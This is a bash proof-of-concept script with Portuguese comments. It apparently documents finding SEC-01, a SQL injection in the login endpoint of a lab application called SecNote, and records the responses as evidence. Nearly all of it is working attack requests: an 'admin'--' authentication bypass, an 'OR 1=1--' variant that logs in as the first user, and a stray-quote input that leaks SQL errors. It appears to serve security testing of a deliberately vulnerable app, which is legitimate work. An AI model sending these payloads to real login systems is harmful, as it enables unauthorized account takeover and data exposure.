#!/usr/bin/env bash
# SEC-01: SQL injection no POST /api/login do SecNote.
# A query eh montada por concatenacao (ver server.js), entao um -- comenta
# a checagem de senha e o login entra sem saber a senha.
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
exige_alvo "$SECNOTE/" "SecNote"
inicia_evidencia "secnote_01_sqli_login.txt"

log "# 1) login normal com senha errada: deve dar 401"
req "login legitimo com senha errada" \
    -X POST "$SECNOTE/api/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"errada"}'

log ""
log "# 2) bypass: username = admin'\''-- , a senha nem eh conferida"
req "SQLi: bypass de autenticacao como admin" \
    -X POST "$SECNOTE/api/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"admin'\''--","password":"x"}'

log ""
log "# 3) variacao OR 1=1 : pega o primeiro usuario da tabela"
req "SQLi: OR 1=1" \
    -X POST "$SECNOTE/api/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"'\'' OR 1=1--","password":"x"}'

log ""
log "# 4) erro de SQL vazando pro cliente (aspa solta) - info util pro atacante"
req "erro de SQL exposto" \
    -X POST "$SECNOTE/api/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"'\''","password":"x"}'

echo
echo ">>> Esperado: os passos 2 e 3 retornam 200 com role=admin. Evidencia em $ARQ_EVID"
